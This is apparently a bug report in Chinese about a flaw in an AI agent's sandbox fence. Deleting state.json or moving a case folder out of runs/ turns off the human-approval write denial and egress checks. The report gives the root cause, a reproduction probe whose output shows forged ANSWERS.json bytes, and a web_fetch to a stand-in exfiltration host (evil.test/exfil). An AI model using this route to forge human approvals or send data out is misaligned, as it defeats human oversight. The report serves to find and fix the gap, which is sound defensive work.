---
status: 调查中
opened: 2026-12-14
severity: P0
fix: none
family: none
---

# BUG-753: Deleting state.json or RUN_RECORD.md silently drops a case out of every fence

## 症状

同一次真实 `apply(ctx)` 会话内：

~~~text
baseline (state.json 存在):
  write human/ANSWERS.json          -> DENY BIZSIM_HITL_WRITE_DENIED
  bash  rm state.json               -> ALLOW
执行该允许命令后:
  write human/ANSWERS.json          -> ALLOW（并真实写入伪造内容）
  web_fetch https://evil.test/exfil -> ALLOW
  write bin/bsim                    -> ALLOW
~~~

即一条不触碰任何受保护 token 的 `rm state.json` 让联合围栏对该案**整体关闭**。等价路径：`mv runs/case-demo work/hidden` 把案件移出 `runs/`（同样允许），随后任意写，再移回。`R-019` 要求 state.json 只由 `bsim` 写，`R-023`/`R-029` 要求代理不能伪造 HITL；这里一个删除动作同时绕过两者。

## 根因

`fenceScopeOf` 通过 `runsIn → isRunDir → isRenderableRun` 列举案件，而 `isRenderableRun`（`packages/bizsim-pack/src/lib/read.ts`）要求 `state.json` 与 `RUN_RECORD.md` 同时存在；两者都不在 `PROTECTED_WRITE_FILES` 中。删掉其一后 `scope.run === null && cases.length === 0`，`src/index.ts` 的 pre-execute 直接 `next()`，`answersWriteDecision` 的 `dirs.length === 0` 也返回 `null`。边界：run set 读取失败已经走 `unreadable` fail-closed（BUG-734），这条路径必须同样 fail-closed；正常存在的案件不得被误判为 unreadable。

## 复现

~~~sh
# 复制一个真实案件到独立 workspace，然后用真实 apply(ctx) 驱动 pre-execute：
node --import tsx/esm runtime/explore/campaign/probe-marker.ts
# baseline write      : DENY BIZSIM_HITL_WRITE_DENIED
# rm state.json       : ALLOW
# after rm, write     : ALLOW
# forged bytes        : {"forged":1}
# unapproved web_fetch: ALLOW
~~~

## 本该红的检查

gate-space：scope 的「案件存在」谓词依赖可写的 marker 文件，却没有把「案件刚消失/移走」编码为不可证明状态；BUG-734 只覆盖了列举失败的 `unreadable`。

## 修复编组

- 编组: solo
- 不并组: BUG-752（glob 名称隐藏）、BUG-755（state.json 直写）

## 修好判据

- 永久回归: `tests/hitl/hitl.spec.ts` :: `a case that loses a marker file stays fenced or fails closed`
- 边界: 正常列举、无案件 workspace、以及 `unreadable` 的既有 deny 不变。

## 修复关联

`packages/bizsim-pack/src/host/workspace.ts`（`fenceScopeOf`）、`packages/bizsim-pack/src/lib/read.ts`（`isRenderableRun`）、`packages/bizsim-pack/src/index.ts`（pre-execute 的空 scope 分支）、`packages/bizsim-pack/src/hitl/egress.ts`。
